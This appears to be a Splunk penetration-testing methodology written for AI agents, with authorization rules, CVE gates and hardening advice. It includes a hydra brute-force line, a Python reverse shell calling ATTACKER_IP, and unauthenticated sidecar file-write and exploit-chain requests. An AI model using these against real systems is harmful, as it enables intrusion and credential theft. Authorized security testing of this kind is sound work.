---
technology: "Splunk Enterprise"
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: monitoring
version: "1.1"
source: "upstream-only methodology expanded to the FastAPI standard (2026-12-03)"
provenance: "upstream-only; zero corpus evidence by design (owner-approved bucket-2 new-unit wave 2026-11-13) — scripted-input and XSLT semantics verified against Splunk documentation/advisories (SVD-2023-1104, SVD-2026-0603; libpq behavior against postgresql.org docs) + rewritten from HackTricks (src/network-services-pentesting/8089-splunkd.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-03: deepened to the [[fastapi-bug-bounty]] standard (triage table, config code-pairs, noise discipline, CVE quick table, falsifiable-claims closeout, References) — current-year advisories verified against advisory.splunk.com (SVD-2026-0302/CVE-2026-20163, SVD-2026-0403/CVE-2026-20204, SVD-2026-0603/CVE-2026-20253, SVD-2026-1007/CVE-2026-76293/76298/76268, SVD-2026-1008), scripted-input script-location rules against help.splunk.com, and the CVE-2026-20253 file-write-to-RCE chain against the SAFE Security watchTowr write-up (2026-09-18). Corrected the Path A Linux reverse-shell connect-back from the target IP to ATTACKER_IP."
last-refresh: 2026-12-03
---

# Splunk bug-bounty methodology

Companion overview: [[splunk]].

Scope: management-port enumeration on 8089 (Splunk Web on 8000), credential takeover, index mining through SPL, and every authenticated-to-RCE path — malicious application with a scripted input, XSLT upload, the CVE-2026-20253 Postgres-sidecar chain, and the current-year `edit_cmd`/`edit_manager_xml`/`apptemp` execution surfaces. Siblings: [[monitoring]], [[kibana]].

**Audience and rules of engagement:** operators working under written authorization who respect the program's rules of engagement. Splunk is a production SIEM — the box you are testing is frequently the customer's detection plane, so every technique here is single-request, low-volume, and evidence-oriented. Credential brute force at scale, search-job floods over large time ranges, and arbitrary file writes are destructive or noisy and are gated below (see **Noise and scope discipline**). State-changing actions (app install, file write, restore) are flagged explicitly; do not run them without authorization that names them.

## Where the money is (triage priority)

Work these in order on a fresh target. Enumeration (Phase 1) and a single credential (Phase 2) unlock everything below them; one admin credential on 8089 is simultaneously total data access and cross-platform code execution.

| Priority | Class | Typical Splunk shape | Typical severity |
|---|---|---|---|
| 1 | Index data access (SPL mining) | any credential → `POST /services/search/jobs` → SPL over every index; logs hold Windows auth events, password resets, `Authorization:` headers, tokens in stack traces | High–Critical |
| 2 | App scripted-input RCE | admin → install `.tgz` app with a `[script://]` stanza → interpreter runs as the Splunk service account; a deployment server fans the same app out to every forwarder | Critical |
| 3 | Unauthenticated RCE (current-year) | Postgres sidecar recovery endpoint (CVE-2026-20253, 10.x); Patroni REST API on search-head-cluster members (CVE-2026-76268) | Critical |
| 4 | Authenticated high-capability RCE | `edit_cmd` → `unarchive_cmd` via `__upload/indexing/preview` (CVE-2026-20163); `edit_manager_xml` → Manager XML command exec (CVE-2026-76293); `apptemp` temp-file RCE for non-admin/power users (CVE-2026-20204) | High–Critical |
| 5 | Credential takeover on 8089 | Basic-auth spray, default `admin:changeme`, reused/weak admin password | High |
| 6 | XSLT RCE (legacy) | lookup-file editing / search-job XSLT on unpatched 9.0.0–9.0.6 / 9.1.0–9.1.1 (CVE-2023-46214) | High |
| 7 | Secret & config disclosure | `splunk.secret`, `authentication.conf` LDAP `bindDNpassword`, `GET /services/properties`, hard-coded sidecar key (CVE-2026-76298) | Medium–High |
| 8 | Role/capability over-grant | roles carrying `edit_cmd`, `edit_manager_xml`, `admin_all_objects`, `edit_scripted` beyond need | Medium |

The single most productive sentence here: **on Splunk, the data plane is the credential plane and the management plane is a code-execution engine.** You rarely need an exploit — you need a credential, and the product's own convenience features (bundled Python, scripted inputs, XSLT, the recovery sidecar) are the post-exploitation primitives.

## Phase 0 — Tooling

A plain `curl` (Basic auth against 8089), a browser for the Splunk Web UI, and any HTTP-Basic brute-force tool. For the sidecar chain: a controllable PostgreSQL listener (any version; the bundled client is PostgreSQL 17.x) and a local `pg_dump`/`pg_restore` pair for reference. Chart payloads need nothing beyond `tar` — an app is a directory tree.

Baseline capture before you touch anything: the unauthenticated REST root, the login page, and the TLS certificate. These are your diff baseline and your version anchor.

```bash
# TLS identity + any CN/SAN that names the host or environment
echo | openssl s_client -connect 198.51.100.10:8089 2>/dev/null | openssl x509 -noout -subject -issuer -dates
```

## Phase 1 — Enumeration

**Precondition:** network reach to 8000 and/or 8089. Record which ports answer — a target exposing only 8000 (web) still proxies the sidecar recovery endpoint (Phase 3 Path C); a target exposing 8089 to you is the Basic-auth management plane in the open.

Port pair and service identity:

```bash
nmap -sV -p 8000,8089 198.51.100.10
# 8000/tcp https — Splunk Web (login form)
# 8089/tcp https — splunkd management (REST, Basic auth)
```

Anonymous recon: the REST root enumerates which resources the instance exposes before authentication, and Splunk Web discloses the version in its footer/about pages:

```bash
curl -k https://198.51.100.10:8089/services
# -> 200 Atom feed <feed ...> listing service endpoints, OR
# -> 401 with WWW-Authenticate: Basic realm="/splunk" (auth required even to list)
curl -ks https://198.51.100.10:8000/en-US/account/login | grep -i version
# -> a Splunk-X.Y.Z build string in the page assets / footer
```

**Decision point — version first.** Every RCE path below is version-gated, so pin the running release before choosing a technique. Unauthenticated, the login page assets and `Server:`/`X-Splunk` style hints are the only source. Authenticated, `GET /services/server/info` is authoritative:

```bash
curl -ks -u admin:'PASSWORD' https://198.51.100.10:8089/services/server/info \
  | grep -iE '<s:key name="version">|build|cpu_arch|os_name'
# -> the exact version → decide: 9.0/9.1 (XSLT), 10.0.x/10.2.x (sidecar), 10.2.x/10.4.x (Patroni), etc.
```

Authentication posture questions, in order: (1) does the login page exist at all (free-license-era deployments could run with authentication disabled — the product documentation of the running release decides, not assumptions); (2) is the admin password a historical default (`admin:changeme`) or an obvious weak value; (3) which users/roles exist once authenticated (`GET /services/authentication/users`).

**Capability enumeration (decide which authenticated RCE path is reachable).** Once you hold any credential, the role-and-capability map tells you whether the high-value authenticated paths (Phase 3 Path D/E) are even available to this account — and which over-granted roles are findings in themselves:

```bash
curl -ks -u user:'PASSWORD' https://198.51.100.10:8089/services/authentication/current-context \
  | grep -iE 'username|roles'
curl -ks -u user:'PASSWORD' 'https://198.51.100.10:8089/services/authorization/roles?count=0' \
  | grep -iE '<title>|imported_capabilities|<s:key name="capabilities">' | head -50
# Flag any non-admin role carrying: edit_cmd, edit_manager_xml, edit_scripted,
# admin_all_objects, edit_user — each converts to an execution or escalation path below.
```

**Evidence to capture in Phase 1:** the unauthenticated `/services` response (200 feed vs 401), the exact version string and its source, the user/role list, and the capability set of the account you hold. These establish *what is reachable* before you send a single exploit request.

## Phase 2 — Credential takeover on 8089

**Precondition:** 8089 reachable and authorization to attempt credential guessing — this is the step most likely to be out of scope or monitored. Splunk logs authentication failures to its own `_audit` index, so a spray is self-reporting inside the very tool you are testing.

Brute/spray over Basic auth (8089 sidesteps the web form and its CSRF token):

```bash
# any Basic-auth capable tool; 8089 takes Basic auth, path /services/
hydra -l admin -P rockyou.txt 198.51.100.10 -s 8089 https-get /services/
```

**Noise discipline (read before running the line above):** prefer a *spray* (one or two high-probability passwords across known usernames) over a *brute* (a wordlist against one account). Start with the two single requests that cost nothing and catch most real wins:

```bash
# 1 — historical default; one request
curl -ks -o /dev/null -w '%{http_code}\n' -u admin:changeme https://198.51.100.10:8089/services/authentication/current-context
# 200 = default never changed (report immediately); 401 = move on
# 2 — confirm the account-lockout posture before any volume
#   (Splunk can lock accounts; a careless brute locks the customer's admin out)
```

A `200` from any credential opens all three surfaces at once — enumerate before pivoting to RCE:

- **Queries (index mining)**: submit SPL asynchronously and poll — the index holds the org's secrets in log form.

```bash
# submit a job; capture the <sid>
curl -ks -u admin:'PASSWORD' https://198.51.100.10:8089/services/search/jobs \
  -d 'search=search * earliest=-30d | stats count by source'
# -> <response><sid>1733_abc...</sid></response>

# poll the job, then fetch results (keep time ranges SMALL — see Noise discipline)
SID=1733_abc...
curl -ks -u admin:'PASSWORD' "https://198.51.100.10:8089/services/search/jobs/$SID" \
  | grep -i dispatchState   # QUEUED -> RUNNING -> DONE
curl -ks -u admin:'PASSWORD' \
  "https://198.51.100.10:8089/services/search/jobs/$SID/results?output_mode=json&count=5"
```

High-yield hunts: Windows security events (4624/4720 logons and account creation), password-reset confirmations, proxy logs with `Authorization:` headers, VPN/portail logs, application exceptions leaking stack traces and tokens, and any index of email or chat. **For the PoC, request `count=1` to `count=5`** — a single record proving the index holds credentials is the finding; dumping the index is exfiltration.

- **User/role enumeration**: `GET /services/authentication/users` (credential reuse candidates — Splunk users are often named after domain accounts).
- **Configuration**: `GET /services/properties` and `GET /services/apps/local` (installed apps, their inputs, and the deployment topology).

**Evidence to capture in Phase 2:** the exact request/response proving the credential works (status line only — redact the password), one `count=1` search result proving sensitive data is reachable (redacted), and the role of the account. For a reused/weak-credential finding, name *which* classic it was (default, dictionary, reused from another tier) — the remediation differs.

## Phase 3 — RCE with an admin (or high-capability) credential

Decision flow: hold admin → **Path A** is universal and reliable. Hold a non-admin credential → check capabilities (Phase 1) for **Path D/E**. No credential at all → the version gates for the unauthenticated **Path C** (sidecar) and the Patroni/temp-file paths decide whether an unauth RCE exists. Always verify the version gate before claiming any path.

### Path A — malicious application (scripted input)

The universal path: package an app whose `inputs.conf` schedules a script; install it through Splunk Web (Apps → Manage Apps → Install app from file) or the REST API (`POST /services/apps/local` with the package); execution starts on the next input interval, as the Splunk service account. **This is a state-changing action — authorize it explicitly before installing.**

Script location is not arbitrary. Per Splunk's documentation, a `script://` path must resolve to one of three locations: `$SPLUNK_HOME/etc/apps/<app>/bin/`, `$SPLUNK_HOME/etc/system/bin/`, or `$SPLUNK_HOME/bin/scripts/`. Bundling the script in your app's `bin/` (below) satisfies this with no extra privilege.

```
splunk_shell/
├── bin/rev.py          # or run.ps1 / rev.sh / rev.bat
└── default/inputs.conf
```

```ini
[script://./bin/rev.py]
disabled = 0
interval = 10
sourcetype = mysourcetype
```

Linux payload (bundled Python, plain stdlib) — connect-back to **your** listener, not the target:

```python
import socket, subprocess, os
s = socket.socket(); s.connect(("ATTACKER_IP", 443))
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
```

Windows payload (`bin/run.ps1`, same wiring): a stock PowerShell TCP-client loop reading commands from the socket, invoking them, and writing output back — the classic Nishang-style one-liner shape with `ATTACKER_IP` and port 443 substituted. Interpretation is per-host: shell, batch, PowerShell, and the release's Python runtime are all valid `script://` targets; pick by platform. Remember deployment reach: on an estate with a deployment server, the same app pushed to forwarders runs as the forwarder service account — frequently `SYSTEM` on Windows.

**Lower-noise PoC.** A reverse shell is loud and leaves a listener. For evidence, a scripted input that writes a timestamp + `whoami`/`id` to a file inside the app and then disables itself proves execution with far less blast radius — report the captured output and the `inputs.conf` stanza, and remove the app when done. Reserve the interactive shell for engagements where that is explicitly in scope.

**Evidence to capture:** the `inputs.conf` stanza, the app package name, the command output proving the service-account context (`id`/`whoami`), and the install event. State explicitly that you removed the app.

### Path B — XSLT upload (CVE-2023-46214)

Affects Splunk Enterprise 9.0.0–9.0.6 and 9.1.0–9.1.1 (Splunk Web component; fixed 9.0.7 / 9.1.2). The product did not safely sanitize user-supplied XSLT: an authenticated user who can get a stylesheet processed — the lookup-file editing workflow in Splunk Web is the documented route, search-job XSLT the other — uploads an XSLT whose extension functions execute code on the instance. Verify the version first; on a patched target this path is dead. The hardening signal to report: `enableSearchJobXslt = false` in `web.conf [settings]` disables the search-job XSLT surface on instances that cannot upgrade.

### Path C — CVE-2026-20253: Postgres sidecar file write → code execution

Gates (verified against SVD-2026-0603 and the watchTowr write-up): Splunk Enterprise **10.0.0–10.0.6** and **10.2.0–10.2.3**; fixed in **10.0.7 / 10.2.4 / 10.4.0**; 9.4 and earlier are unaffected (sidecars were introduced in 10.x); Splunk Cloud is not affected. CVSS 9.8, unauthenticated, CISA KEV-listed with observed exploitation in June 2026. The sidecar (a Go service) binds loopback, but Splunk Web proxies it at `/en-US/splunkd/__raw/v1/postgres/`, and the recovery handlers enforce no application authentication — an arbitrary Basic-auth username is forwarded verbatim to the PostgreSQL client programs. The sidecar is enabled by default on cloud/AWS deployments and may be absent or disabled on some on-prem (notably Windows) builds — verify before claiming.

Non-destructive reachability check (an empty POST): `400` with a decode error (`Failed to decode request`) means the request reached the handler and credentials were accepted without validation (**affected**); `401` means a patched build blocked it; `404` means the sidecar is not installed.

```bash
curl -kis -X POST 'https://198.51.100.10:8000/en-US/splunkd/__raw/v1/postgres/recovery/backup' \
  -H 'Authorization: Basic Og=='     # Og== = base64 of a bare colon (empty user:pass)
# -> 400 "Failed to decode request"  => affected, reachable
# -> 401                              => patched
# -> 404                              => sidecar absent
```

The backup handler effectively runs `pg_dump -h localhost -p <port> -w -U <basic-user> -f <backupFile> -Fc <database>`, and the sibling `recovery/restore` handler runs `pg_restore`. Two fields cross trust boundaries:

- `backupFile` reaches `-f` unconstrained — absolute paths or `../` traversal create/truncate any file writable by the Splunk OS account (this is the advisory's own primitive: unauthenticated arbitrary file creation and truncation). A successful backup returns `200` with JSON echoing `backupFile` and `"state":"BackupPending"`.
- `database` is the final connection argument, and `pg_dump`/`pg_restore` accept a libpq **connection string** there, overriding the fixed `-h localhost` — injectable keys include `host=`, `hostaddr=`, `dbname=`, `passfile=`, and `options=`. `hostaddr=198.51.100.20 dbname=lab` redirects the dump at your PostgreSQL listener.

```bash
# file-creation primitive only (authorized environments; this truncates the target path)
curl -ks 'https://198.51.100.10:8000/en-US/splunkd/__raw/v1/postgres/recovery/backup' \
  -H 'Authorization: Basic Og==' -H 'Content-Type: application/json' \
  --data '{"database":"hostaddr=198.51.100.20 dbname=lab","backupFile":"/tmp/lab.dump"}'
```

**Escalation to execution (research chain, authorized environments only).** Verified against the watchTowr/SAFE Security write-up:

1. **Arm the archive.** On your PostgreSQL 17 listener (trust auth), author a database whose dump contains a `plpgsql` function that calls `lo_export`, plus a table carrying a `CHECK` constraint that invokes that function during row restore. The custom-format dump's TOC orders function → table → data so the constraint fires on `COPY`.
2. **Write the file as the service.** Call `recovery/restore` with `database` set to a connection string that points at Splunk's own loopback Postgres *and* supplies `passfile=/opt/splunk/var/packages/data/postgres/.pgpass` — the restore authenticates locally with the service's own stored password, never disclosing it — and `backupFile` pointing at the archive you staged in step 1. When the restore replays, the `CHECK` constraint runs the function, and `lo_export` writes attacker-controlled bytes over a file the Splunk account owns (the write-up overwrites a Splunk-shipped Python module, e.g. under `etc/apps/splunk_secure_gateway/bin/`). A `COPY ... TO PROGRAM` variant during replay is the direct-command alternative.
3. **Trigger execution.** splunkd runs the overwritten module on the next restart / input interval; the PoC writes `id` output into the web-served static directory and reads it back at `/en-US/static/...` unauthenticated. Execution lands as the `splunk` account, not root.

Preconditions to verify before claiming the full chain: the version gate; outbound reach from target to your listener (step 1 implies the target connects out to dump/restore your DB); the `.pgpass` present at the expected path; and a writable execution target that Splunk later runs. If only step-C-reachability and the file-creation primitive are demonstrable, report *that* (unauthenticated arbitrary file write as the Splunk account) — it is already Critical and does not require you to complete the RCE.

### Path D — `edit_cmd` → `unarchive_cmd` injection (CVE-2026-20163)

Gates (verified against SVD-2026-0302): Splunk Enterprise 9.3.0–9.3.9, 9.4.0–9.4.8, 10.0.0–10.0.3; fixed 9.3.10 / 9.4.9 / 10.0.4 (and 10.2.0+). CVSS 8.0, **authenticated** — requires a role carrying the high-privilege `edit_cmd` capability (CWE-77). An operator who can reach `/splunkd/__upload/indexing/preview` and controls the `unarchive_cmd` parameter runs arbitrary shell commands, because input is insufficiently sanitized when previewing uploaded files before indexing. This is the current-year reason to flag any non-admin role carrying `edit_cmd` (Phase 1 capability enumeration): the capability *is* the vulnerability on an unpatched build. Hardening to report where upgrade is blocked: remove `edit_cmd` from the role; set `unarchive_cmd_start_mode = direct` in `props.conf`; and define an explicit `allowed_unarchive_commands` allowlist in `server.conf [general]`.

### Path E — `edit_manager_xml` → Manager XML command execution (CVE-2026-76293)

Gates (verified against the October 2026 advisory wave, SVD-2026-1007): fixed in 9.4.16 / 10.0.11 / 10.2.8 / 10.4.4. CVSS 7.2, **authenticated** — a user holding the high-privilege `edit_manager_xml` capability runs commands as the Splunk Enterprise service account through Splunk Web Manager XML. Same shape as Path D: an over-granted capability is the finding. Companion in the same wave: **CVE-2026-76298** (CVSS 8.8) — a hard-coded cryptographic key in the Postgres sidecar lets a user *without* the admin or power role derive the database superuser password and run OS commands on search-head-cluster members; fixed 10.2.8 / 10.4.4, interim mitigation `[postgres] disabled = true` in `server.conf` (do not disable on instances using Edge Processor, OpAmp, or SPL2 pipelines).

### Current-year unauthenticated / low-priv notes

- **CVE-2026-76268** (October 7 advisory, CVSS 9.8, **unauthenticated**): the Patroni REST API on search-head-cluster members runs OS commands for anyone with network reach to that interface. Affects below 10.2.7 / 10.4.3. If you can reach a cluster member's Patroni port, this is an unauth RCE independent of Splunk auth — verify the version and the interface exposure.
- **CVE-2026-20204** (SVD-2026-0403, CVSS 7.1, **low-privilege**): improper isolation of temporary files under `$SPLUNK_HOME/var/run/splunk/apptemp` lets a user *without* the admin or power role reach RCE by uploading a malicious file to that temp directory (requires Splunk Web enabled and user interaction). Fixed 9.3.11 / 9.4.10 / 10.0.5 / 10.2.1; workaround is disabling Splunk Web.

### VULNERABLE / SECURE — configuration and capability pairs

Splunk's failure modes are configuration and capability assignment, not source code. The pairs below are what to look for and what to recommend.

Scheduled execution via a scripted input — the Path A primitive, which should never exist in an untrusted app:

```ini
# VULNERABLE — an installed app schedules code as the Splunk service account
[script://./bin/rev.py]
disabled = 0
interval = 10

# SECURE — scripted/custom inputs disabled where not needed; app install restricted
# in the role: NO edit_scripted capability, NO admin_all_objects
# inputs.conf: no unreviewed [script://] stanzas; prefer modular inputs with
#   a vetted, signed app, installed only through a change-controlled pipeline
```

Role capabilities — the authenticated-RCE surface (Paths D/E) is a capability grant:

```ini
# VULNERABLE — a non-admin "analyst" role carrying execution-grade capabilities
[role_analyst]
edit_cmd = enabled            # CVE-2026-20163 unarchive_cmd RCE on unpatched builds
edit_manager_xml = enabled    # CVE-2026-76293 Manager XML command exec
edit_scripted = enabled       # can register script:// inputs → Path A

# SECURE — capabilities scoped to task; execution-grade capabilities admin-only
[role_analyst]
search = enabled
list_inputs = enabled
# edit_cmd / edit_manager_xml / edit_scripted / admin_all_objects: NOT granted
```

Postgres sidecar — the Path C/E surface on 10.x:

```ini
# VULNERABLE — unpatched 10.0.0–10.0.6 / 10.2.0–10.2.3 with the sidecar reachable
#   (default on cloud/AWS); recovery endpoint proxied unauthenticated via Splunk Web

# SECURE — patched to 10.0.7 / 10.2.4 / 10.4.0+; or, where upgrade is blocked:
[postgres]
disabled = true    # server.conf — breaks Edge Processor / OpAmp / SPL2 pipelines; verify first
# plus: restrict network access to Splunk Web (8000) to management ranges only
```

Web-surface hardening — shrinks Path B/D exposure where upgrade lags:

```ini
# web.conf [settings]
enableSearchJobXslt = false    # kills the search-job XSLT RCE surface (Path B)
# props.conf + server.conf: unarchive_cmd_start_mode = direct, allowed_unarchive_commands allowlist (Path D)
```

## Phase 4 — Host-side evidence (filesystem access)

On a host with `$SPLUNK_HOME` readable, record before touching content:

- `etc/auth/splunk.secret` — the instance key for configuration credentials (backups may hold older distinct values);
- `etc/system/local/authentication.conf` — may carry an LDAP `bindDNpassword` (encrypted; needs the key above);
- app `default/inputs.conf` / `local/inputs.conf` + `bin/` — every `script://` stanza is a scheduled execution with provenance. Do not assume a recovered app password doubles as a Windows account password — they are separate stores.

**Decision point — what the key buys you.** `splunk.secret` decrypts the `$7$...`-prefixed encrypted values in the `.conf` files (LDAP bind passwords, forwarder output credentials, app secrets). An encrypted value *without* the matching `splunk.secret` is inert — capture both, from the same instance (and its backups, which can carry a *different*, older key). Report the recovered plaintext as a credential finding only after you have confirmed what it authenticates to.

**Evidence to capture:** the file paths and the fact of the secret's presence (never paste the raw `splunk.secret` or a decrypted password into a report body — reference it by location and type, redacted). For a `script://` persistence finding, the stanza plus the `bin/` script contents are the provenance record.

## Phase 5 — Detection and hardening signals to report

- 8089 exposed beyond management ranges; Basic-auth brute patterns against `/services/` (visible in the instance's own `_audit` index — note that your own testing is logged there).
- App installs outside change windows (`POST /services/apps/local`, "Install app from file" events), new `script://` stanzas, scripts in app `bin/` matching shell/Python reverse-shell shapes.
- For 10.x: sidecar enabled + Splunk Web reachable = CVE-2026-20253 exposure; remediation is 10.0.7/10.2.4/10.4.0 or `[postgres] disabled = true`; watch for `POST` to `/v1/postgres/recovery/{backup,restore}`, outbound PostgreSQL connections from the Splunk host, and unexpected `pg_dump`/`pg_restore` file writes. The hard-coded-key issue (CVE-2026-76298) and the Patroni RCE (CVE-2026-76268) share the search-head-cluster attack surface — restrict cluster-internal ports.
- Authenticated RCE capabilities: audit which roles carry `edit_cmd`, `edit_manager_xml`, `edit_scripted`, `admin_all_objects`; on unpatched builds each is a live RCE (CVE-2026-20163 / CVE-2026-76293). Where upgrade lags: `unarchive_cmd_start_mode = direct` + `allowed_unarchive_commands` allowlist.
- XSLT: patched release or `enableSearchJobXslt = false`; alert on stylesheet uploads.
- Credential hygiene: no shared admin across tiers, MFA on Splunk Web where supported, forwarder service accounts documented so app-push reach is known.

## Noise and scope discipline — what NOT to do at volume

Splunk is the customer's detection plane; careless testing both corrupts your own evidence and generates the alerts the SOC is paid to chase. The discipline, concretely:

- **Credential guessing:** spray (few passwords, many accounts) over brute (many passwords, one account); confirm the lockout policy first (a brute can lock the customer's `admin`); every attempt is written to `_audit`. Never run a `rockyou`-scale wordlist against a production SIEM without that being named in scope.
- **Search jobs:** keep `earliest`/`count` small — `earliest=-30d | ...` over a busy indexer cluster is a resource event, and a large result fetch is data exfiltration. A `count=1` record proving the index holds credentials is the finding; the rest is impact narrative, not something to download.
- **File-write primitives (Path C):** `backupFile` *truncates* the target path — never aim it at anything the instance needs (config, binaries, indexes). Use a scratch path under `/tmp` and prove creation, not destruction.
- **State-changing RCE (Paths A–E):** app install, restore replay, and overwrite are all persistent changes. Gate them on explicit authorization, prefer a write-a-file-and-read-it-back PoC over an interactive reverse shell, and clean up (remove the app, delete the proof file, note the cleanup in the report).
- **Deployment-server fan-out:** an app pushed to a deployment server reaches *every* forwarder. Do not install a scripted-input app on a deployment server unless estate-wide execution is explicitly authorized — the blast radius is the whole fleet.

## Verified CVE quick table (weighted to current-year)

All rows verified against advisory.splunk.com / NVD / the cited research at the 2026-12-03 refresh. Version gates are load-bearing — re-confirm the exact running build against `GET /services/server/info` before claiming any row.

| CVE | Advisory | Class | Gate (affected → fixed) | Auth | Note |
|---|---|---|---|---|---|
| CVE-2026-20253 | SVD-2026-0603 | Unauth file write → RCE (Postgres sidecar) | 10.0.0–10.0.6, 10.2.0–10.2.3 → 10.0.7 / 10.2.4 / 10.4.0 | None | CVSS 9.8; KEV-listed, exploited June 2026; sidecar default-on in cloud/AWS |
| CVE-2026-76268 | Oct 7 advisory | Unauth RCE (Patroni REST API, SHC members) | below 10.2.7 / 10.4.3 | None | CVSS 9.8; requires reach to the cluster Patroni interface |
| CVE-2026-20163 | SVD-2026-0302 | Authn RCE (`unarchive_cmd` via `__upload/indexing/preview`) | 9.3.0–9.3.9, 9.4.0–9.4.8, 10.0.0–10.0.3 → 9.3.10 / 9.4.9 / 10.0.4 | `edit_cmd` | CVSS 8.0; mitigate by removing `edit_cmd`, `unarchive_cmd_start_mode=direct` |
| CVE-2026-76293 | SVD-2026-1007 | Authn command exec (Manager XML) | → 9.4.16 / 10.0.11 / 10.2.8 / 10.4.4 | `edit_manager_xml` | CVSS 7.2; runs as the Splunk service account |
| CVE-2026-76298 | SVD-2026-1007 | Low-priv RCE (hard-coded sidecar key) | → 10.2.8 / 10.4.4 | non-admin/power | CVSS 8.8; derive DB superuser password on SHC members |
| CVE-2026-20204 | SVD-2026-0403 | Low-priv RCE (`apptemp` temp files) | → 9.3.11 / 9.4.10 / 10.0.5 / 10.2.1 | non-admin/power | CVSS 7.1; needs Splunk Web + user interaction |
| CVE-2023-46214 | SVD-2023-1104 | Authn RCE (unsafe XSLT) | 9.0.0–9.0.6, 9.1.0–9.1.1 → 9.0.7 / 9.1.2 | authenticated | legacy; dead on patched builds; mitigate `enableSearchJobXslt=false` |
| CVE-2023-46213 | SVD-2023-1103 | Stored XSS (search "show syntax highlighted") | 9.0.0–9.0.6, 9.1.0–9.1.1 → 9.0.7 / 9.1.2 | authenticated | log-poisoning → analyst session |

The October 2026 wave (SVD-2026-1007/1008) also carried CVSS 9.9 CVEs (CVE-2026-76299 improper access control, CVE-2026-76302 improper neutralization, CVE-2026-76531 in Splunk SOAR) whose exploitation conditions Splunk had not fully disclosed at the refresh date — treat them as "patch-gate present, technique unconfirmed," not as a method, until an advisory or research defines the technique. **Do not invent a PoC for an unconfirmed CVE.**

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a checklist you ticked is not. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated request reaches a management/recovery handler | `/services` returns 401 and the sidecar probe returns 401/404 on a patched 10.x build (Phase 3 Path C) |
| A default or weak admin credential exists | `admin:changeme` and the program-approved spray all return 401; lockout policy confirmed enforced (Phase 2) |
| Any credential can read secret-bearing index data | a `count=1` SPL probe over approved indexes returns no credential-shaped data, or the account lacks `search` on those indexes (Phase 2) |
| An admin credential converts to host code execution | app install is restricted and `edit_scripted`/`admin_all_objects` are not granted to the account (Phase 3 Path A) |
| A non-admin role carries an execution-grade capability | no role outside admin carries `edit_cmd`, `edit_manager_xml`, or `edit_scripted` (Phase 1, Paths D/E) |
| The running build is exposed to a current-year RCE gate | `GET /services/server/info` shows a version at or above every fixed version in the CVE table |
| Encrypted config secrets are recoverable | `splunk.secret` is not readable to you and no `$7$` value is exposed without it (Phase 4) |
| Deployment-server reach amplifies one credential to the fleet | no deployment-server relationship is present, or app push is change-controlled (Path A note) |

The one claim you can rarely close from outside: whether the sidecar is *present-but-disabled* vs *absent* on an on-prem build without the version in hand — name it as a verification step for the customer, not a property you proved remotely.

## References

- Splunk advisory SVD-2026-0603, CVE-2026-20253 (Postgres sidecar unauth file creation/truncation) — https://advisory.splunk.com/advisories/SVD-2026-0603
- NVD, CVE-2026-20253 — https://nvd.nist.gov/vuln/detail/CVE-2026-20253
- SAFE Security / watchTowr write-up, CVE-2026-20253 file-write-to-RCE chain (2026-09-18) — https://safe.security/resources/blog/cve-2026-20253-splunk-enterprise-10-x-unauthenticated-arbitrary-file-write-to-rce-via-postgresql-sidecar-recovery-endpoint/
- The Hacker News, CVE-2026-20253 pre-auth RCE reporting — https://thehackernews.com/2026/06/critical-splunk-enterprise-flaw-lets.html
- Elastic prebuilt rule, Splunk Postgres recovery body injection — https://www.elastic.co/docs/reference/security/prebuilt-rules/rules/network/initial_access_splunk_postgres_recovery_body_injection
- Splunk advisory SVD-2026-0302, CVE-2026-20163 (`unarchive_cmd` RCE via `/splunkd/__upload/indexing/preview`) — https://advisory.splunk.com/advisories/SVD-2026-0302
- Splunk advisory SVD-2026-0403, CVE-2026-20204 (`apptemp` temp-file RCE) — https://advisory.splunk.com/advisories/SVD-2026-0403
- SecurityWeek, Splunk Enterprise code-execution patch (SVD-2026-0403) — https://www.securityweek.com/splunk-enterprise-update-patches-code-execution-vulnerability/
- eSecurityPlanet, Splunk October 2026 critical vulnerabilities (SVD-2026-1007/1008; CVE-2026-76268/76293/76298/76299/76302/76531) — https://www.esecurityplanet.com/vulnerabilities/news-splunk-critical-vulnerabilities-october-2026/
- CSA Singapore alert, critical Splunk Enterprise vulnerabilities — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2026-145/
- Splunk advisory SVD-2023-1104, CVE-2023-46214 (unsafe XSLT RCE) — https://advisory.splunk.com/advisories/SVD-2023-1104
- Splunk advisory SVD-2023-1103, CVE-2023-46213 (search-page stored XSS) — https://advisory.splunk.com/advisories/SVD-2023-1103
- Splunk docs: Get data from scripted inputs (script location rules) — https://help.splunk.com/en/splunk-enterprise/get-started/get-data-in/10.4/get-other-kinds-of-data-in/get-data-from-apis-and-other-remote-data-interfaces-through-scripted-inputs
- Splunk advisory feed (current advisories) — https://advisory.splunk.com/feed.xml
- HackTricks, 8089 splunkd pentesting (CC BY-NC 4.0) — https://book.hacktricks.xyz/network-services-pentesting/8089-splunkd
